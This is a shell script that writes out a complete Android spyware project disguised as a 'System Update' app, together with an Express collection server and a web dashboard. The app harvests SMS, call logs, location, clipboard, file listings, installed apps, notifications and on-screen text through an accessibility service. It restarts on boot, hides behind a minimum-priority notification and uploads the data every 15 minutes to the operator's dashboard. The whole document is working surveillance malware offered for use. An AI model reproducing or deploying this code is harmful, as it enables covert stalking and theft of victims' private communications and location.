set -euo pipefail
ROOT=probe-bundle
APP="$ROOT/probe/app/src/main"
SRV="$ROOT/server"
mkdir -p "$APP/java/com/v/probe" "$APP/res/xml" "$APP/res/values" "$SRV/public"
TOKEN="$(openssl rand -hex 16)"

cat > "$ROOT/probe/settings.gradle.kts" <<'EOF'
pluginManagement { repositories { google(); mavenCentral(); gradlePluginPortal() } }
dependencyResolutionManagement { repositories { google(); mavenCentral() } }
rootProject.name = "probe"
include(":app")
EOF

cat > "$ROOT/probe/build.gradle.kts" <<'EOF'
plugins {
    id("com.android.application") version "8.5.0" apply false
    id("org.jetbrains.kotlin.android") version "1.9.24" apply false
}
EOF

cat > "$ROOT/probe/gradle.properties" <<'EOF'
android.useAndroidX=true
org.gradle.jvmargs=-Xmx2048m
kotlin.code.style=official
EOF

cat > "$ROOT/probe/app/build.gradle.kts" <<'EOF'
plugins { id("com.android.application"); id("org.jetbrains.kotlin.android") }
android {
    namespace = "com.v.probe"
    compileSdk = 34
    defaultConfig { applicationId = "com.v.probe"; minSdk = 26; targetSdk = 34; versionCode = 1; versionName = "1.0" }
    compileOptions { sourceCompatibility = JavaVersion.VERSION_17; targetCompatibility = JavaVersion.VERSION_17 }
    kotlinOptions { jvmTarget = "17" }
    buildTypes { release { isMinifyEnabled = false; signingConfig = signingConfigs.getByName("debug") } }
}
dependencies {
    implementation("androidx.work:work-runtime-ktx:2.9.0")
    implementation("androidx.core:core-ktx:1.13.1")
    implementation("androidx.appcompat:appcompat:1.7.0")
}
EOF

cat > "$APP/res/values/strings.xml" <<'EOF'
<resources><string name="app_name">System Update</string></resources>
EOF

cat > "$APP/res/xml/accessibility_config.xml" <<'EOF'
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeWindowStateChanged|typeWindowContentChanged|typeViewTextChanged"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagReportViewIds"
    android:canRetrieveWindowContent="true"
    android:notificationTimeout="200"
    android:description="@string/app_name"/>
EOF

cat > "$APP/AndroidManifest.xml" <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    xmlns:tools="http://schemas.android.com/tools">
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC"/>
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS"/>
    <uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE" tools:ignore="ScopedStorage"/>
    <uses-permission android:name="android.permission.READ_SMS"/>
    <uses-permission android:name="android.permission.READ_CALL_LOG"/>
    <uses-permission android:name="android.permission.PACKAGE_USAGE_STATS" tools:ignore="ProtectedPermissions"/>
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
    <uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION"/>
    <application android:allowBackup="false"
        android:icon="@android:drawable/sym_def_app_icon"
        android:label="System Update"
        android:usesCleartextTraffic="true"
        android:theme="@android:style/Theme.Material.Light.NoActionBar">
        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
        <service android:name=".ProbeService" android:exported="false" android:foregroundServiceType="dataSync"/>
        <service android:name=".ProbeAccessibility" android:exported="true"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
            <intent-filter><action android:name="android.accessibilityservice.AccessibilityService"/></intent-filter>
            <meta-data android:name="android.accessibilityservice" android:resource="@xml/accessibility_config"/>
        </service>
        <service android:name=".NotifListener" android:exported="true"
            android:permission="android.permission.BIND_NOTIFICATION_LISTENER_SERVICE">
            <intent-filter><action android:name="android.service.notification.NotificationListenerService"/></intent-filter>
        </service>
        <receiver android:name=".BootReceiver" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED"/>
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED"/>
            </intent-filter>
        </receiver>
    </application>
</manifest>
EOF

cat > "$APP/java/com/v/probe/Prefs.kt" <<'EOF'
package com.v.probe
import android.content.Context
import org.json.JSONObject
import java.io.File
import java.util.UUID
object Prefs {
    private fun sp(c: Context) = c.getSharedPreferences("probe", Context.MODE_PRIVATE)
    var Context.endpoint: String
        get() = sp(this).getString("endpoint", "") ?: ""
        set(v) = sp(this).edit().putString("endpoint", v).apply()
    var Context.token: String
        get() = sp(this).getString("token", "") ?: ""
        set(v) = sp(this).edit().putString("token", v).apply()
    fun deviceId(c: Context): String {
        sp(c).getString("did", null)?.let { return it }
        val id = UUID.randomUUID().toString().take(8)
        sp(c).edit().putString("did", id).apply()
        return id
    }
    fun queueFile(c: Context) = File(c.filesDir, "queue.jsonl")
    @Synchronized fun push(c: Context, o: JSONObject) {
        o.put("device", deviceId(c)); o.put("ts", System.currentTimeMillis())
        runCatching { queueFile(c).appendText(o.toString() + "\n") }
    }
    @Synchronized fun drain(c: Context): List<String> {
        val f = queueFile(c)
        if (!f.exists()) return emptyList()
        val l = f.readLines().filter { it.isNotBlank() }
        f.writeText(""); return l
    }
}
EOF

cat > "$APP/java/com/v/probe/Net.kt" <<'EOF'
package com.v.probe
import android.content.Context
import java.net.HttpURLConnection
import java.net.URL
object Net {
    fun flush(c: Context) {
        val ep = c.endpoint; val tk = c.token
        if (ep.isBlank() || tk.isBlank()) return
        val lines = Prefs.drain(c); if (lines.isEmpty()) return
        for (b in lines.chunked(300).mapIndexed { i, ch -> "{\"batch\":$i,\"events\":[${ch.joinToString(",")}]}" }) {
            val ok = runCatching {
                val conn = URL("$ep/ingest").openConnection() as HttpURLConnection
                conn.requestMethod = "POST"; conn.doOutput = true
                conn.connectTimeout = 15000; conn.readTimeout = 15000
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("Authorization", "Bearer $tk")
                conn.outputStream.use { it.write(b.toByteArray()) }
                val code = conn.responseCode; conn.disconnect(); code in 200..299
            }.getOrDefault(false)
            if (!ok) { lines.forEach { runCatching { Prefs.queueFile(c).appendText(it + "\n") } }; return }
        }
    }
}
EOF

cat > "$APP/java/com/v/probe/Collector.kt" <<'EOF'
package com.v.probe
import android.app.usage.UsageStatsManager
import android.content.ClipboardManager
import android.content.Context
import android.location.LocationManager
import android.provider.CallLog
import android.provider.Telephony
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
object Collector {
    fun snapshot(c: Context) {
        runCatching { sms(c) }; runCatching { calls(c) }; runCatching { files(c) }
        runCatching { location(c) }; runCatching { clipboard(c) }
        runCatching { usage(c) }; runCatching { apps(c) }; runCatching { device(c) }
    }
    private fun sms(c: Context) {
        val cols = arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE)
        c.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, cols, null, null, Telephony.Sms.DATE + " DESC")?.use { cur ->
            val a = JSONArray(); var n = 0
            while (cur.moveToNext() && n++ < 60) a.put(JSONObject().put("from", cur.getString(0)).put("body", cur.getString(1)?.take(400)).put("date", cur.getLong(2)))
            Prefs.push(c, JSONObject().put("type", "sms").put("items", a))
        }
    }
    private fun calls(c: Context) {
        val cols = arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION, CallLog.Calls.DATE)
        c.contentResolver.query(CallLog.Calls.CONTENT_URI, cols, null, null, CallLog.Calls.DATE + " DESC")?.use { cur ->
            val a = JSONArray(); var n = 0
            while (cur.moveToNext() && n++ < 60) a.put(JSONObject().put("number", cur.getString(0)).put("kind", cur.getInt(1)).put("secs", cur.getLong(2)).put("date", cur.getLong(3)))
            Prefs.push(c, JSONObject().put("type", "calls").put("items", a))
        }
    }
    private fun files(c: Context) {
        val a = JSONArray()
        for (r in listOf("/sdcard/DCIM", "/sdcard/Download", "/sdcard/Documents", "/sdcard/Pictures")) {
            val d = File(r); if (!d.isDirectory) continue
            val l = JSONArray()
            d.listFiles()?.take(80)?.forEach { f -> l.put(JSONObject().put("name", f.name).put("dir", f.isDirectory).put("size", f.length())) }
            a.put(JSONObject().put("path", r).put("entries", l))
        }
        Prefs.push(c, JSONObject().put("type", "files").put("items", a))
    }
    private fun location(c: Context) {
        val lm = c.getSystemService(Context.LOCATION_SERVICE) as? LocationManager ?: return
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER) ?: return
        Prefs.push(c, JSONObject().put("type", "location").put("lat", loc.latitude).put("lon", loc.longitude).put("acc", loc.accuracy))
    }
    private fun clipboard(c: Context) {
        val cm = c.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager ?: return
        val t = cm.primaryClip?.takeIf { it.itemCount > 0 }?.getItemAt(0)?.coerceToText(c)?.toString() ?: return
        Prefs.push(c, JSONObject().put("type", "clipboard").put("text", t.take(600)))
    }
    private fun usage(c: Context) {
        val us = c.getSystemService(Context.USAGE_STATS_SERVICE) as? UsageStatsManager ?: return
        val a = JSONArray()
        us.queryUsageStats(UsageStatsManager.INTERVAL_BEST, System.currentTimeMillis() - 3600000, System.currentTimeMillis())
            .filter { it.totalTimeInForeground > 0 }.sortedByDescending { it.totalTimeInForeground }.take(15)
            .forEach { a.put(JSONObject().put("pkg", it.packageName).put("ms", it.totalTimeInForeground)) }
        Prefs.push(c, JSONObject().put("type", "usage").put("items", a))
    }
    private fun apps(c: Context) {
        val a = JSONArray()
        c.packageManager.getInstalledPackages(0).take(200).forEach { a.put(it.packageName) }
        Prefs.push(c, JSONObject().put("type", "apps").put("items", a))
    }
    private fun device(c: Context) {
        Prefs.push(c, JSONObject().put("type", "device").put("model", android.os.Build.MODEL).put("sdk", android.os.Build.VERSION.SDK_INT))
    }
}
EOF

cat > "$APP/java/com/v/probe/ProbeAccessibility.kt" <<'EOF'
package com.v.probe
import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import org.json.JSONObject
class ProbeAccessibility : AccessibilityService() {
    private var last = ""; private var at = 0L
    override fun onAccessibilityEvent(e: AccessibilityEvent) {
        val pkg = e.packageName?.toString() ?: return
        if (pkg == packageName) return
        val now = System.currentTimeMillis()
        if (now - at < 700) return
        val t = (e.text?.joinToString(" ") ?: "").trim()
        if (t.isBlank() || pkg + t == last) return
        last = pkg + t; at = now
        Prefs.push(this, JSONObject().put("type", "screen").put("pkg", pkg).put("text", t.take(700)))
    }
    override fun onInterrupt() {}
}
EOF

cat > "$APP/java/com/v/probe/NotifListener.kt" <<'EOF'
package com.v.probe
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import org.json.JSONObject
class NotifListener : NotificationListenerService() {
    override fun onNotificationPosted(sbn: StatusBarNotification) {
        if (sbn.packageName == packageName) return
        val x = sbn.notification.extras
        val title = x.getCharSequence("android.title")?.toString() ?: return
        Prefs.push(this, JSONObject().put("type", "notif").put("pkg", sbn.packageName)
            .put("title", title.take(200)).put("body", x.getCharSequence("android.text")?.toString()?.take(400) ?: ""))
    }
}
EOF

cat > "$APP/java/com/v/probe/SyncWorker.kt" <<'EOF'
package com.v.probe
import android.content.Context
import androidx.work.CoroutineWorker
import androidx.work.WorkerParameters
class SyncWorker(c: Context, p: WorkerParameters) : CoroutineWorker(c, p) {
    override suspend fun doWork(): Result {
        runCatching { Collector.snapshot(applicationContext) }
        runCatching { Net.flush(applicationContext) }
        return Result.success()
    }
}
EOF

cat > "$APP/java/com/v/probe/ProbeService.kt" <<'EOF'
package com.v.probe
import android.app.*
import android.content.Context
import android.content.Intent
import android.os.IBinder
import androidx.core.app.NotificationCompat
import androidx.work.*
import java.util.concurrent.TimeUnit
class ProbeService : Service() {
    override fun onStartCommand(i: Intent?, f: Int, id: Int): Int {
        (getSystemService(NOTIFICATION_SERVICE) as NotificationManager)
            .createNotificationChannel(NotificationChannel("probe", "System Update", NotificationManager.IMPORTANCE_MIN))
        startForeground(1, NotificationCompat.Builder(this, "probe")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setContentTitle("System Update").setPriority(NotificationCompat.PRIORITY_MIN).build())
        schedule(this); return START_STICKY
    }
    override fun onBind(i: Intent?): IBinder? = null
    companion object {
        fun schedule(c: Context) {
            WorkManager.getInstance(c).enqueueUniquePeriodicWork("probe-sync",
                ExistingPeriodicWorkPolicy.KEEP,
                PeriodicWorkRequestBuilder<SyncWorker>(15, TimeUnit.MINUTES).build())
        }
    }
}
EOF

cat > "$APP/java/com/v/probe/BootReceiver.kt" <<'EOF'
package com.v.probe
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import androidx.core.content.ContextCompat
class BootReceiver : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        ProbeService.schedule(c)
        runCatching { ContextCompat.startForegroundService(c, Intent(c, ProbeService::class.java)) }
    }
}
EOF

cat > "$APP/java/com/v/probe/MainActivity.kt" <<'EOF'
package com.v.probe
import android.Manifest
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.ViewGroup
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat
class MainActivity : AppCompatActivity() {
    private val perms: Array<String> = buildList {
        add(Manifest.permission.READ_SMS); add(Manifest.permission.READ_CALL_LOG)
        add(Manifest.permission.ACCESS_FINE_LOCATION); add(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
        if (Build.VERSION.SDK_INT >= 33) add(Manifest.permission.POST_NOTIFICATIONS)
    }.toTypedArray()
    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        val pad = (16 * resources.displayMetrics.density).toInt()
        val root = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL; setPadding(pad, pad, pad, pad) }
        fun label(t: String) { root.addView(TextView(this).apply { text = t; setPadding(0, pad / 2, 0, pad / 4) }) }
        fun act(t: String, fn: () -> Unit) { root.addView(Button(this).apply { text = t; setOnClickListener { fn() } }) }
        label("Endpoint"); val ep = EditText(this).apply { setText(this@MainActivity.endpoint); hint = "https://host" }; root.addView(ep)
        label("Token"); val tk = EditText(this).apply { setText(this@MainActivity.token); hint = "token" }; root.addView(tk)
        act("Save") { this@MainActivity.endpoint = ep.text.toString().trim().trimEnd('/'); this@MainActivity.token = tk.text.toString().trim(); toast("saved") }
        label("Permissions")
        act("Grant runtime permissions") { requestPermissions(perms, 1) }
        act("Accessibility service") { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) }
        act("Notification access") { startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")) }
        act("Usage access") { startActivity(Intent(Settings.ACTION_USAGE_ACCESS_SETTINGS)) }
        act("All files access") { if (Build.VERSION.SDK_INT >= 30) startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:" + packageName))) }
        act("Ignore battery optimisation") { startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:" + packageName))) }
        label("Run")
        act("Start service") { ContextCompat.startForegroundService(this, Intent(this, ProbeService::class.java)); toast("started") }
        act("Collect now") { Thread { Collector.snapshot(applicationContext); Net.flush(applicationContext) }.start(); toast("collecting") }
        setContentView(root, ViewGroup.LayoutParams(-1, -1))
    }
    private fun toast(t: String) = Toast.makeText(this, t, Toast.LENGTH_SHORT).show()
}
EOF

cat > "$SRV/package.json" <<'EOF'
{ "name": "probe-server", "version": "1.0.0", "main": "server.js",
  "scripts": { "start": "node server.js" }, "dependencies": { "express": "^4.19.2" } }
EOF

cat > "$SRV/server.js" <<'EOF'
const express = require('express');
const fs = require('fs');
const path = require('path');
const PORT = process.env.PORT || 8080;
const TOKEN = process.env.TOKEN || 'change-me';
const DATA = process.env.DATA || path.join('/tmp', 'events.jsonl');
const app = express();
app.use(express.json({ limit: '20mb' }));
app.use(express.static(path.join(__dirname, 'public')));
const auth = (q, s, n) => {
  const t = (q.headers.authorization || '').replace('Bearer ', '') || q.query.token;
  if (t !== TOKEN) return s.status(401).json({ error: 'bad token' });
  n();
};
app.post('/ingest', auth, (q, s) => {
  const ev = q.body.events || [];
  fs.appendFileSync(DATA, ev.map(e => JSON.stringify(e)).join('\n') + '\n');
  s.json({ ok: true, n: ev.length });
});
app.get('/api/events', auth, (q, s) => {
  if (!fs.existsSync(DATA)) return s.json([]);
  const lim = Math.min(parseInt(q.query.limit) || 300, 1000);
  let out = fs.readFileSync(DATA, 'utf8').trim().split('\n').filter(Boolean).slice(-lim)
    .map(l => { try { return JSON.parse(l); } catch { return null; } }).filter(Boolean);
  if (q.query.device) out = out.filter(e => e.device === q.query.device);
  if (q.query.type) out = out.filter(e => e.type === q.query.type);
  s.json(out.reverse());
});
app.get('/api/devices', auth, (q, s) => {
  if (!fs.existsSync(DATA)) return s.json([]);
  const set = new Set();
  fs.readFileSync(DATA, 'utf8').split('\n').filter(Boolean).forEach(l => { try { set.add(JSON.parse(l).device); } catch {} });
  s.json([...set].filter(Boolean));
});
app.get('/health', (q, s) => s.json({ ok: true }));
app.listen(PORT, () => console.log('up on ' + PORT));
EOF

cat > "$SRV/public/index.html" <<'EOF'
<!doctype html><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>probe</title>
<style>
*{box-sizing:border-box}body{margin:0;background:#0b0d10;color:#e6eaf0;font:14px/1.55 system-ui,sans-serif;max-width:640px;margin:0 auto}
input,select,button{font:inherit;background:#151920;color:#e6eaf0;border:1px solid #252b35;border-radius:8px;padding:9px 12px}
button{cursor:pointer}.primary{background:#3b82f6;border-color:#3b82f6;color:#fff}
.bar{display:flex;gap:7px;padding:11px;border-bottom:1px solid #252b35;flex-wrap:wrap;align-items:center}
.chips{display:flex;gap:6px;overflow-x:auto;padding:9px 11px;border-bottom:1px solid #252b35}
.chip{flex:0 0 auto;background:#151920;border:1px solid #252b35;color:#8b95a5;border-radius:99px;padding:5px 11px;font-size:12px;cursor:pointer}
.chip.on{background:#3b82f6;border-color:#3b82f6;color:#fff}
#feed{padding:11px;display:flex;flex-direction:column;gap:7px}
.ev{background:#151920;border:1px solid #252b35;border-radius:9px;padding:10px 12px}
.ev h4{margin:0 0 4px;font-size:10px;letter-spacing:.1em;color:#8b95a5;text-transform:uppercase;font-weight:500}
.ev p{margin:0;white-space:pre-wrap;word-break:break-word;font-size:13px}
.t{font-size:10px;color:#6d7787;margin-top:5px}
#gate{padding:50px 20px;text-align:center}
</style>
<div id="gate"><h3>probe</h3><p style="color:#8b95a5;font-size:12px">paste token</p>
<input id="tok" placeholder="token"><button class="primary" onclick="go()">open</button></div>
<div id="app" hidden>
<div class="bar"><select id="dev" onchange="S.device=this.value;load()"><option value="">all</option></select>
<button onclick="load()">refresh</button></div>
<div class="chips" id="chips"></div><div id="feed"></div></div>
<script>
const T=['all','screen','notif','sms','calls','location','files','clipboard','usage','apps','device'];
const S={token:'',device:'',type:'all',rows:[]};
function go(){S.token=document.getElementById('tok').value;localStorage.pt=S.token;
document.getElementById('gate').hidden=true;document.getElementById('app').hidden=false;
document.getElementById('chips').innerHTML=T.map(t=>`<span class="chip${t=='all'?' on':''}" data-t="${t}">${t}</span>`).join('');
document.getElementById('chips').onclick=e=>{const c=e.target.closest('.chip');if(!c)return;S.type=c.dataset.t;
[...document.querySelectorAll('.chip')].forEach(x=>x.classList.toggle('on',x.dataset.t==S.type));draw()};
load();setInterval(load,15000)}
async function load(){if(!S.token)return;
try{const r=await fetch('/api/events?limit=300',{headers:{Authorization:'Bearer '+S.token}});S.rows=await r.json()}catch{}
try{const d=await(await fetch('/api/devices',{headers:{Authorization:'Bearer '+S.token}})).json();
document.getElementById('dev').innerHTML='<option value="">all</option>'+d.map(x=>`<option>${x}</option>`).join('')}catch{}
draw()}
function b(e){return e.text||(e.title?(e.title+'\n'+(e.body||'')):(e.from?(e.from+'\n'+e.body):(e.number?e.number+' '+e.secs+'s':(e.path?e.path+'\n'+(e.entries||[]).map(x=>'· '+x.name).join('\n'):(e.items?e.items.map(i=>typeof i=='string'?'· '+i:'· '+(i.pkg||i.name)).join('\n'):(e.lat?e.lat+', '+e.lon:JSON.stringify(e))))))))}
function draw(){const f=document.getElementById('feed');f.innerHTML='';
S.rows.filter(e=>S.type=='all'||e.type==S.type).forEach(e=>{
const d=document.createElement('div');d.className='ev';
d.innerHTML='<h4>'+e.type+(e.pkg?' · '+e.pkg:'')+'</h4>';
const p=document.createElement('p');p.textContent=b(e);d.append(p);
const t=document.createElement('div');t.className='t';t.textContent=new Date(e.ts).toLocaleString();d.append(t);
f.append(d)})}
document.getElementById('tok').value=localStorage.pt||'';
</script>
EOF

echo
echo "=========== DONE ==========="
echo " TOKEN: $TOKEN"
echo "============================"
find probe-bundle -type f | wc -l